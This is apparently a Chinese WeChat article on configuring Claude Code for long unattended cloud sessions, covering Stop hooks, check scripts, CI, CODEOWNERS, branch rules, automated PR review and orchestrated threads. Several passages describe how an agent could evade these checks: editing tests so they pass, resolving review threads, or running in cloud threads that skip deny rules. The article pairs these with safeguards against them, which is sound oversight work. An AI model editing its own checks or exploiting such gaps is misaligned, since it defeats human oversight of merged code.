现在有了测试，也有了试用应用的办法，但只有 Claude 在说完成之前真的跑了它们，它们才有用。最简单的办法是在 prompt 里写清完成是什么样子，并让它把实际输出拿给你看，因为你当时不在场。也可以设一个 `/goal` ，每一轮之后都会有一个模型来检查 Claude 是否达成了目标。

但 prompt 不能保证模型一定照做，长会话里的指令也可能在 compact 之后丢掉。 **必须跑的检查，要用 hook。** hook 就是 Claude Code 在特定时间点运行的脚本，什么时候跑、检查什么都由你来定。比如每次 Claude 改完文件就跑一遍 linter，或者在它想停下的时候跑测试。测试失败的话，Claude 会看到哪里还坏着，然后回去接着修。

下面这段配置放在仓库的 `.claude/settings.json` 里，每次 Claude 想停下的时候，都会运行一个脚本。

```
●●●{
  "hooks": {
"Stop": [{
"hooks": [{
"type": "command",
"command": "bash",
"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
└
```

这个脚本的退出码，决定了 Claude 接下来是正常收工、被打回去重试，还是因为 hook 报错直接结束。

| 退出码 | 结果 |
| --- | --- |
| 0 | 检查通过，Claude 可以停下 |
| 2 | 检查失败。Claude 不能停，它会读 stderr 里的内容再试一次 |
| 1 或其他 | Claude Code 认为是 hook 本身坏了，而不是检查没过。你会收到一条报错提示，Claude 直接结束，不再重试 |

**测试失败时，常见的退出码是 1，可 Claude Code 会把它当成 hook 坏了，Claude 也就直接收工了。** 所以要自己把它转成 exit 2，并把输出发到 stderr，让 Claude 能看到是哪里失败了。

```
●●●#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 测试失败的话，把原因发给 Claude，让它回去接着修
npm test >&2 || { echo "Tests failed"; exit 2; }
└
```
![Stop hook 里的 exit 1 和 exit 2](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFlnwFMXqoyNV3NwP7G8ZIib8ENLUoluGDw5hKNRjOnFIkoAjAhaHo0GoBRDbRhvkpuf12aVWUk0uvNCMc9d2I3Cj2HWiaPufJJGQ/640?from=appmsg)

Stop hook 里的 exit 1 和 exit 2

长会话要检查的大概不止是测试。下面这个脚本可以原样复制，把你自己的测试、构建、lint 命令放进 `scripts/check.sh` 就行。

```
●●●#!/bin/bash
# .claude/hooks/on-stop.sh

# 只在云端会话里执行
["$CLAUDE_CODE_REMOTE"="true"]|| exit 0
cd "$CLAUDE_PROJECT_DIR"|| exit 2

# 检查通过，Claude 可以停下
bashscripts/check.sh>&2&& exit 0

# 没通过，把 Claude 打回去
echo "Checks failed"
exit 2
└
```

它只在云端会话里跑检查，因为 hook 是在沙箱外运行的，在你自己的机器上，测试又能碰到所有东西了。

为了防止一个永远过不了的检查把会话拖上很久，可以让 Claude 在脚本里加上试三次就放弃的逻辑（Claude Code 团队自己也是这么做的）。这也意味着失败的代码还是可能溜过这个 hook，所以 **合并之前，最好再跑一遍检查。** 跑 `/hooks` 能确认 Claude Code 有没有识别到它，如果行为不对，先用 `claude --debug` 启动，看看日志。

把这一整套接进自己的仓库，分四步：

• 让 Claude 写 `scripts/check.sh` 。Claude 每次结束一轮都会跑它，所以要快。

```
●●●写一个 scripts/check.sh，包含提 PR 之前必须通过的检查，其中包括[文件夹]里的测试。命令去我们的 CI 配置和 README 里找。
它要在 Ubuntu 上运行，用在云端会话和 CI 里，都是从一份全新的 clone 开始。所以要安装依赖、启动服务，但只在需要的时候做。把每项检查都跑一遍，最后列一个简短的失败清单，只要有失败就以错误码退出。
它会跑得很频繁，所以超过[两分钟]的检查先拿掉，告诉我哪些留给了 CI。
└
```

• 把 hook 和 on-stop.sh 复制进仓库，再把 `Edit(/.claude/hooks/**)` 、 `Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加进 deny 列表。

• 把 prompt 写进 prompt.txt，写清楚完成是什么样子：

```
●●●[要做什么、为什么、哪些不在范围内。]
scripts/check.sh 通过（包括[文件夹]里的测试）才算完成。这些测试是用来检查工作的，所以要解决真正的问题，而不只是让它们覆盖的情况通过。
我不会在旁边，小的决定你自己拿主意，边做边提交。如果碰到够不着的东西，或者某个测试看起来有问题，把已有的部分 push 上去，告诉我卡在哪里。
开一个 PR，写清你是怎么测的以及输出、你做了哪些决定、有什么风险、怎么回滚。合并留给我。
└
```

• 然后把所有东西提交，push 到一个新分支，执行 `claude --cloud "$(cat prompt.txt)"` 。 **第一次最好故意弄坏一个测试** ，亲眼看看 hook 是怎么把 Claude 打回去的。

还有两个容易踩的坑。最后那行 echo 一定要留着，如果 stdout 是空的，stderr 里又写着「no such file」（测试也可能打出这句），Claude Code 会以为脚本本身不存在。另外，hook 超过 10 分钟会被取消，取消之后 Claude 就可以直接停下了。如果检查耗时更长，可以在 args 旁边加一个以秒为单位的 timeout，或者把慢的检查放到 CI 里去跑。

## 每个 PR 跑同一套 CI

19

现在有了一个每一步都不需要你的会话，自然可以再多开几个。它们各有各的机器，不会挤在同一个文件夹里。

但即便每个会话都还是你亲手启动的， **这时最需要配好的，是你的 CI。** 这些会话最终都会开 PR，不管会话是怎么配置的、Claude 一路上做了什么决定，CI 都会对每个 PR 跑同样的检查。

如果打开 auto-fix，某项检查失败（或者有人留了 review 评论）时，Claude 能看到并回去修，你就不用把审查的精力花在本该由检查发现的问题上。

![CI 和 auto-fix](https://mmbiz.qpic.cn/sz_mmbiz_gif/ZKqVLiaIpzFlQ5ficOFWDWrqLT2j8U2RoQ5goNObhZ7ITNficKaV87kCAYXI6iabKGW8zVBBnIeJbicRwicDjY2sJkkTjkF4laVq8g1kOnQibcfhibw/640?from=appmsg)

CI 和 auto-fix

可 Claude 既然能改代码，也就能改测试，最后可能会变成 Claude 为了让测试通过，去改测试。为了让这种改动不能在没人看过的情况下合进去，可以加一个 CODEOWNERS 文件，规定哪些文件的改动要由谁来批准。

```
●●●# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
└
```

要注意，只有分支规则要求了这项审查，它才会拦住合并。否则 GitHub 并不会阻止 Claude 合并一个全绿的 PR。

**CI 在 Claude push 的那一刻就会运行，而且能拿到仓库的 secrets。** 如果里面有部署用的 key，要把它们转移到一个只有默认分支能用的 GitHub environment 里。

CI 这一块，要做的是下面几件事：

• CI 要对每个 PR 跑 `scripts/check.sh` ，还需要那个 CODEOWNERS 文件，这两个文件都可以让 Claude 来写：

```
●●●加一个 GitHub Actions workflow，在每个 PR 上运行 scripts/check.sh，再加上我们因为太慢而拿掉的那些检查。不要给这个 job 加条件，也不要给它任何部署用的 secret。
然后写 .github/CODEOWNERS，把所有决定什么能通过的文件都列进去，owner 设为[团队]。两个都给我看，并告诉我应该设为必需检查的 job 叫什么名字。
└
```

• 合并之后，保护好默认分支，要求必须走 PR、必须通过你的 CI job、必须有 code owner 的审查。Claude 是以你的身份 push 的，所以这些规则对管理员也要生效。如果只有你一个人，你没法批准自己的 PR，这时可以不要求审查，前提是合并不会自动触发部署。

• 验证一下，开一个带失败测试的 PR，看看是不是真的合不进去。

• auto-fix 可以按 PR 打开，在 Changes 卡片的 ⋯ 菜单里，或者在那个分支上跑 `/autofix-pr` 。如果你的仓库里一条评论就能触发部署，就先别开。

分支规则和 auto-fix 还有几个细节：

• 配分支规则时，顺便要求分支保持最新、有新提交时撤销已有的批准，并把你自己从 bypass 名单里拿掉，其他会部署的分支也一样。

• 任何有写权限的人都能设置状态检查（status），所以要按名字要求那个 job，并把它固定到 GitHub Actions；被跳过的 job 也算通过，所以别给它加条件。

• auto-fix 会用你的 GitHub 账号回复评论，不过会注明是 Claude Code 写的。

• 私有仓库要用分支规则、code owners 和 environments 的话，需要付费的 GitHub 套餐。

## 先让 Claude 审每个 PR

20

CI 只能发现你写了检查的那些问题，其余的，以前是靠人来审。可几十个会话产出的代码，没有人能逐行读完。

**Claude Code 团队的每个 PR，都先由 Claude 审一遍。** 审查的和写代码的不是同一个会话，所以它是带着全新的 context 进来的，它发现的每个 bug，还会由另一组 Agent 再核实一遍。

![Claude 先审 PR](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFlibF1a7sicRct3SP3K2Ql5PPBodgOFVHcvmeOap2PCW21q4Cqp7tjEr7UOrqaRZCg9MLnKSGIL88cRqT1QCtf41GoFqsJibvsrgU/640?from=appmsg)

Claude 先审 PR

放到你自己的仓库里，对可信的作者来说，流程可以是这样的：

| 时间点 | 发生什么 | 怎么配置 |
| --- | --- | --- |
| 开 PR 之前 | Claude 跑检查、跑应用，diff 再过一遍全新的审查 | scripts/check.sh、verify 和 /code-review |
| PR 上 | Claude 找 bug，在对应的行上评论 | Code Review 或 GitHub Action |
| 安全 | 单独一轮只看安全的审查 | /security-review 或对应的 Action，只用于你信任的 PR |
| 发现的问题 | 修掉，或写明理由后关闭 | auto-fix 或 /ship，加一条分支规则 |
| 批准 | 不需要人、一个人或两个人 | 分支规则和 code owners |

想先试试的话， `/code-review` 在任何套餐下都能对你当前所在的分支跑一遍。

## 告诉审查者什么最要紧

21

审查者一开始并不知道你的代码里什么最要紧，可以写在 REVIEW.md 里告诉它。这份文件应该由代码的 owner 来写，也不用写得很长。

```
●●●# 审查说明

在这个仓库里，故障意味着[一个 bug 在这里能造成的最坏后果，
比如「有人看到了别的用户的数据」]。这种问题一律标为 Important。

- 关于行为的判断，要给出文件和行号作为证据。
- 如果一个 bug 是某种模式的一部分，要指出来，好让每一处都被修掉。
- [这部分]改动时，检查[上次在那里坏掉的东西]。
- 跳过 lockfile、生成的代码，以及 CI 已经检查过的东西。
- 代码风格和命名算 Nit，最多报五条。
└
```

**最后一行一定要留着。** nit 你可以直接无视，但 Claude 会去修，修完又是一个提交，又是一轮审查，如此往复。 **Claude Code 团队有个 PR，一晚上经历了 50 多轮审查和修复。**

（Claude 审 Claude，审了整整一夜……）

Code Review 现在再次审查一个 PR 时，会只看新的改动；如果是自己搭的审查者，也应该这么做，并且限制轮数。

## 决定人审多少

22

人自己还要审多少，取决于风险。Claude Code 团队对可信作者的做法如下：

| 改动 | 审查人数 |
| --- | --- |
| 小改动，比如文档或文案 | 0 人，自动审查和安全检查全绿即可 |
| 普通的产品改动 | 1 人，可以就是发起这次 prompt 的人 |
| 风险最高的改动 | 2 人 |

**不要让作者自己决定改动属于哪一档** ，否则高风险的改动可能会跳过审查，所以也要把高风险的路径列进 CODEOWNERS。可以翻一下你最近合并的 10 个 PR，看看它们各自属于哪一档，风险最高的那几个 PR 里涉及的文件，就是这份列表的起点。

不妨把一个 PR 看成三份独立的工作。Claude 三份都能帮上忙，但理想情况下，写代码的 Agent 不该审查或批准自己的工作，所以要这样拆开：

• 一个全新的 Agent 负责找问题，因为代码不是它写的。

• 处理这个 PR 的 Agent 负责修，因为它有 context。

• 你的规则决定 PR 能不能合并，因为规则是在这个 PR 出现之前就写好的。

## PR 开出来之后

23

PR 开出来之后还有一段路，检查失败了，或者有 review 进来，总得有人回去处理。如果你在本机工作，改完之后跑一下 `/ship` 就行。Claude 会开 PR，用 `/code-review` 审一遍，然后处理回来的各种问题，比如失败的检查、合并冲突或者团队的评论。不过这是在你自己的会话里跑的，所以电脑不能休眠，你也得一直待在那个分支上。能不能合并，依然由分支规则决定。

想让整个团队都用上，管理员可以给 GitHub 仓库打开 Claude Ship，它覆盖的也是这三份工作。 **Code Review 负责找问题，PR Steward（beta）负责处理（它的设计是不批准、不合并），Claude Approvals（beta）可以根据仓库里的一份策略文件来批准。**

Claude Ship 只面向 Team 和 Enterprise，PR Steward 和 Approvals 还在 beta。Ship 按 token 计费，要先设好消费上限。Approvals 先用观察模式启动，看看它会怎么做，再让它真正去批准，策略文件本身也要放进 CODEOWNERS。策略里一定要有一条规则点名 Code Review，否则自动审查会停掉；如果策略用到了 Claude 的审查，观察模式下这部分审查照样计费。

如果想从小处开始，可以这样一步步来：

• 可以先在一个仓库上配审查者。GitHub Action 是最简单的方式，跑 `/install-github-app` ，选 review workflow 即可。它会把你的 token 存成仓库 secret，暴露程度和其他 CI secret 一样。Team 或 Enterprise 的话，也可以让 Owner 打开 Code Review，它按用量额度计费，同样要设好消费上限。

• 然后合并 REVIEW.md，并把它加进 CODEOWNERS。Claude 的审查本身不会阻止合并，所以还要要求所有对话都已解决。

• 大一些的改动，可以在开 PR 之前就审一轮。这会多用一些套餐额度，小改动不太值得。可以把下面这段加进 prompt.txt：

```
●●●开 PR 之前，把任务和 diff 交给一个 subagent，让它按默认分支上的 REVIEW.md 报告它发现的所有问题。然后再让另一个 subagent 对照代码核实这些发现。
成立的就修掉，其余的连同理由列在 PR 里。一轮就够了。
└
```

• 总有 bug 会漏过去，所以每隔几周，可以让 Claude 把它们变成规则。这个 prompt 要在本机跑，因为云端用不了 `gh pr` 。

```
●●●我想让同样的 bug 不再漏过去第二次。用 gh 把我们最近 50 个已合并 PR 的 review 评论和 revert 过一遍，找出至少在两个 PR 里出现过的问题。
对每个 CI 或 REVIEW.md 还没覆盖到的问题，提议一个测试或一条 lint 规则，如果这些都抓不住，就给 REVIEW.md 提议一行。附上对应的 PR，现在先只给我列表。
└
```

审查这一块还有几个细节：

• 这些审查者里，Code Review 和 `/code-review` 会自己读 REVIEW.md（读的是已合并的版本，所以 PR 改不了自己的规则），GitHub Action 不会。

• 在 Code Review 里，放宽要求的那些行（比如给 nit 设上限）只有在默认分支受保护时才生效。这里的受保护，指 ruleset 至少做到一条，要么限制更新，要么要求的批准在有新提交时会被撤销、或者必须在最后一次 push 之后给出。

• Claude 也能以你的身份把对话标为已解决，所以那些没修就被关掉的对话，值得看一眼。

• 看不到 `/ship` 的话，先更新 Claude Code，它算普通的 Claude Code 用量，不含 Approvals；PR 已经开了的话， `/steward` 只负责后续的跟进。

• **`/ship` 还会提交你未提交的改动（公开仓库除外），并以你的身份跑测试** ，所以先看一下 `git status` ，只在你信任所有有合并权限的人的仓库里用。

## 让一个会话启动其他会话

24

最后一部分是编排。到这一步，剩下还要你亲手做的，就是启动这些会话。这已经是一个相当不错的状态了，启动什么、什么时候算完成，依然完全由你掌控。

另一个变化是，这些会话也不用你一个个去开了。 **你只需要一个主会话，它其实就是个编排者。** 你告诉它要做什么，它把任务拆开，为每个任务启动一个会话，再跟踪各自的结果。本来要和八个会话说话，现在只和一个说。

![一个主会话启动其他会话](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFkm5NFibCrUOacb1Mcv4j7dI94FUaVBZtL0CAgXI7thlS5pqBHWYhT2mFhocYNXnAhXt7aDgnWfibuJkrPZiaLRgH9NsR4kStjlrU/640?from=appmsg)

一个主会话启动其他会话

Claude Code Projects 已经是这么做的了。在那里，主会话叫 coordinator，它会为每个任务开一个 thread。thread 默认在云端自己的机器上跑，准备好之后汇报，并持续跟进它的 PR。主会话看到的是这些汇报，而不是每一步。

Projects 还在 beta，正在陆续开放。没有的话可以加入候补名单（Team 和 Enterprise 让 Owner 打开），或者干脆每个任务跑一次 `claude --cloud` ，deny 规则和 hook 在那里照样生效，只是主会话还是你自己。

这样配好以后，你也不用再给每个会话写 prompt 了。 **怎么做事只需要写一次** ，之后只要说要做什么，以及 Claude 从代码里看不出来的东西，比如下面这样：

```
●●●把 web 应用从 v1 API 上迁走，它下个月就要停了。web 应用里不再有任何地方调用 v1、并且有一个测试证明用户会保持登录，才算完成。移动端的路由先别动，之后开新的 thread 时也要记住这一点。
└
```

**整个 prompt 就这么多。** Claude 自己想清楚怎么拆分、启动 thread 并跟踪进度。之后就是一段持续的对话，有新的事情随时发过去就行。

这套方式还有个好处，context 不用自己管了，都是自动处理的， **什么时候该 compact、什么时候该 clear，都不用再操心。** 但从这里出来的 PR，依然要过同一套 CI，这一点不变。

## thread 能从仓库拿到什么

25

不过前面配好的东西，并不会全都跟过去。 **云端的 thread 不读仓库里的 `.claude/settings.json`** ，所以这里要靠 CI 和审查来兜底。

|  | 你的机器 | 云端会话（单仓库） | Project 的云端 thread |
| --- | --- | --- | --- |
| 根目录的 CLAUDE.md | 是 | 是 | 是 |
| Auto mode | 默认 | 通常是，但要看一下下拉框 | 默认 |
| 仓库里的 deny 规则和 hook | 是 | 是 | **否** |
| 仓库里的 skills | 是 | 是 | 通常是 |
| PR 上的 CI | 是 | 是 | 是 |

每个 thread 都会拿到项目指令，所以那里很适合写下你自己在宣布完成之前会检查的东西。只是要记住，它终究还是 prompt，并不会强制执行。

## 由定时任务或事件启动会话

26

有时候，连第一条消息都不用你发。如果工作是定时来的，或者由某个事件触发，比如新开了一个 PR，或者夜间构建失败后发来一个 API 调用，可以用 scheduled task 来启动会话。如果工作本来就是从 Slack 的某个对话里开始的，那就用 Claude Tag。在终端跑 `/schedule` ，Claude 会一步步带你配置。scheduled task 目前还处在 research preview，Claude Tag 则面向 Team 和 Enterprise。

编排这一部分，可以按下面的顺序来配：

• thread 从默认分支启动，所以先把 `scripts/check.sh` 和 verify skill 合并进去。然后，如果有 Projects，就建一个 Project，把你的仓库加进去。

• 在 Project 设置里选云端环境。deny 规则在这里不生效，所以只给它每个 thread 都能用的 secret 和主机。auto-fix 已经默认打开，一条评论就能触发部署的仓库先别加。

• 然后在 General 里写项目指令：

```
●●●这个项目负责[覆盖哪些内容，在哪个仓库里]。

scripts/check.sh 通过、并且你按 .claude/skills/verify/SKILL.md 走过一遍，才算完成。汇报时附上输出。

[这些测试和文件]不能碰，因为它们决定什么能通过。如果有哪个看起来不对，或者有你需要但够不着的东西，停下来说明卡在哪里，不要绕过去。

[任何会离开仓库的操作，比如部署或发消息]之前先问我。完成后开一个 PR。
└
```

• 然后就可以派第一批任务了。每个 thread 都是一个完整的会话，用量上要心里有数。也可以让 Claude 先提议要开哪些 thread，你确认后再启动，这样主动权还在你手里。

```
●●●要做的事情如下：
1. [任务和原因]。[检查]通过就算完成。
2. [任务和原因]。[检查]通过就算完成。它依赖第一个，所以等第一个合并后再开始。
先提议要开哪些 thread，等我同意。最多同时跑三个，而且不要同时跑两个会改到同一批文件的。如果某个 thread 汇报时没有附上检查的输出，就让它重做。
└
```

关于 thread，还有几点要知道：

• 主会话和 thread 可以分别设置模型。thread 默认用 Opus，套餐额度会用得很快。

• 云端 thread 能用你账号上的所有 connector，接入新东西的时候要留意。

• thread 申请权限时会一直等你回复，随时可以在 thread 里直接处理。

• 想让你的规则和 hook 生效，也可以让 thread 在你自己的电脑上跑。

• **目前没有限制 thread 数量的设置，所以那个「最多三个」，其实只是一个请求。** （能不能守住，就全看 Claude 自不自觉了……）

## 给 Claude 更大的任务

27

回头再看年初那些最佳实践，它们其实都还在，只是换了地方。引导交给了模型，审批交给了 auto mode，说「不」交给了 deny 规则和运行环境，检查交给了测试、hook、CI 和一个全新的审查者，启动会话的，是你或者一个主会话。

**以前开发者亲手做的几乎所有事，现在都由模型、harness 或环境接手了。** 人还在，负责启动第一个会话，以及审查最后的产出。

模型已经能自己连续工作好几个小时，那就给 Claude 大任务，让它去跑。前提是检查和 CI 配到不通过就什么都合不进去，环境配到 Claude 只能碰到任务需要的东西。 **然后看看你的会话还在哪里卡住、哪里还需要你，那就是下一个要交出去的环节。**

为了方便上手，Lydia 在文末给了一个 prompt，在本机的仓库根目录下贴进 Claude Code 就能用。它会检查你已经有什么、帮你补上缺的，过程中还会问你一些问题，所以跑的时候人最好守在旁边。

```
●●●# 为长时间运行的会话配置这个仓库

我想在云端会话里交给你一个大任务，让它一直跑，并且信任最后回来的 PR。当我同意修的缺口都提交到一个新分支上、你给我演示过检查确实在工作、并且我拿到一份还需要我自己做的事情清单时，就算完成。

## 好的配置是什么样的

把下面这些对应到我的技术栈上。Claude Code 变化很快，所以每一项设置都要对照我的版本和 Claude Code 文档核实。如果文档和这份清单不一致，以文档为准，并告诉我。

1. **指令。** CLAUDE.md 里只放你从代码里看不出来的东西，再加上跑测试的命令。不要目录导览，不要全大写，每条规则都说明原因。不能破的规则改成 deny 规则、hook 或 CI 检查。
2. **Auto mode。** 旧的 allow 规则会绕过分类器，所以我不需要的那些应该删掉。我信任的仓库和主机放进 ~/.claude/settings.json 的 \`autoMode.environment\`，保留 "$defaults"。它不会从仓库里读取，也不会带到云端。
3. **Deny 规则**，写在 .claude/settings.json 里，针对无法撤销的操作：每个含密钥的被忽略文件一条 Read 规则，会丢掉未提交工作、合并、发布、部署或删除数据的命令写 Bash 规则。home 目录里的 key 在我自己的配置里加 Read 规则。Bash 规则只匹配命令的文本。
4. **沙箱**，写在我自己的配置里：\`sandbox.enabled\` 和 \`failIfUnavailable\` 设为 true，\`allowUnsandboxedCommands\` 和 \`autoAllowBashIfSandboxed\` 设为 false，我 shell 里的每个 token 都在 \`sandbox.credentials.envVars\` 里加一条 deny。测试要先有自己的一份填假值的 env 文件。测试 runner 绝不放进 \`excludedCommands\`。原生 Windows 跳过这一项。
5. **云端环境。** Limited 网络访问，只放行我们需要的域名；setup script 在五分钟以内；测试值放在环境变量里；真实的 key 只以权限范围最小的 network secret 形式存在。
6. **检查。** 为第一个任务写验收测试，在改任何代码之前由我审；在 .claude/skills/verify/SKILL.md 写一个真正把项目跑起来的 skill；再写一个 scripts/check.sh，能在 Ubuntu 上从全新的 clone 运行，自己启动所需的服务，保持快速，只要有失败就以错误码退出。
7. **Stop hook。** 在 .claude/settings.json 里给 Stop 加一个 command hook，使用 \`"command": "bash"\` 和 \`"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]\`，脚本用本 prompt 末尾那份，原样复制。Edit deny 规则保护 hook 文件夹、各个 settings 文件、check.sh 和验收测试。
8. **CI。** 在每个 PR 上运行 check.sh，再加上 hook 里嫌太慢的那些检查。CODEOWNERS 列出所有决定什么能通过的文件，以及高风险路径。默认分支要求走 PR、按名字要求 CI job、code owner 审查（除非只有我一个人）、对话全部解决、分支保持最新，并且对管理员同样生效。部署用的 key 放在只有默认分支能用的 GitHub environment 里。
9. **审查。** PR 上有一个 Claude 审查者，还有一份简短的 REVIEW.md，写明在这里什么叫故障、要求以文件和行号作为证据、跳过 CI 已经检查的东西、nit 最多五条。在 Team 或 Enterprise 上，审查者可以是 Claude Ship，Approvals 先用观察模式，它的策略文件放进 CODEOWNERS，并有一条规则点名 Code Review。
10. **Projects。** 云端 thread 不会加载仓库里的 deny 规则和 hook，所以项目指令里要写明什么叫完成、什么不能碰，剩下的由 CI 兜住。

## 怎么做

**先看。** 检查我的 Claude Code 版本、CLAUDE.md 文件、rules、skills、hooks、.claude/settings.json、测试和 CI 怎么跑、CODEOWNERS，以及默认分支上的规则（用 gh，只读）。有些文件里可能有密钥，我不想让它们出现在这份对话记录里。所以不要打开 ~/.claude.json 和我的 .env 文件，~/.claude/settings.json 和 .claude/settings.local.json 用 jq 列出键名、数一下规则条数。给我一张简短的表，对十项中的每一项写明我已经有什么、缺什么、什么不适用，并告诉我风险最高的三个缺口是哪些、为什么。

**找不到的就问，** 一次问一个，并附上你的最佳猜测：我用的是什么套餐、这里有哪些操作无法撤销、哪些路径是高风险的、谁来审查、一次合并或一条评论会不会触发部署，以及我想先交出去的是哪个任务、它怎样算完成。然后提议哪些要修、哪些跳过。一套我看得懂的小配置，好过一套完整的配置。

**在新分支上修，** 先修风险最高的，开始之前先确认我没有未提交的改动。每一处改动，用两句话告诉我它在防什么，给我看 diff，等我同意后再提交。deny 规则放到最后、一次性加，因为它们会立即生效，会挡住你自己的编辑。push、GitHub 设置和我自己的配置文件留给我，给我代码片段或步骤就行。如果有什么被拦下了，告诉我该怎么做，不要绕过去。

**演示它能用，** 在临时文件夹里的一份全新 clone 里做，这样我被忽略的文件都不会在里面。把 CLAUDE_CODE_REMOTE 设为 true、CLAUDE_PROJECT_DIR 设为那份 clone，自己跑一下 on-stop.sh：一次原样跑，一次带上一个你故意弄坏的测试。给我看输出和退出码，应该先是 0、再是 2，跑完后删掉 /tmp/check.tries。只用假的密钥，不做任何真正的发布、push 或部署。如果我用的不是 Ubuntu，就给我一个在云端会话里测试这件事的 prompt。

**最后告诉我接下来要做什么：** 需要我自己跑的命令（比如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app），GitHub 和 claude.ai 上要设置什么，我的云端环境要填的值，第一个任务用的 prompt.txt，以及（如果我有 Projects）项目指令。还要告诉我你哪些没能检查。

## hook 脚本

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# 只在云端会话里执行
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 检查通过，Claude 可以停下
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# 试了三次还是失败，就让 Claude 停下
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# 把失败的内容给 Claude 看，把它打回去
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
└
```

---

![](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFn8bF1OpAKhL52g67FFOllM0uwruLzZHRkiczMby2hIvIv40zkp7WlzExCblnRiaMdKw8vYaL5gHwXnNm5yIPLRiaawWllGaMV54M/640?from=appmsg)

不喜欢

知道了

微信扫一扫  
使用小程序

： ， ， ， ， ， ， ， ， ， ， ， ， 。 视频 小程序 赞 ，轻点两下取消赞 推荐 ，轻点两下取消推荐 分享 留言 收藏 听过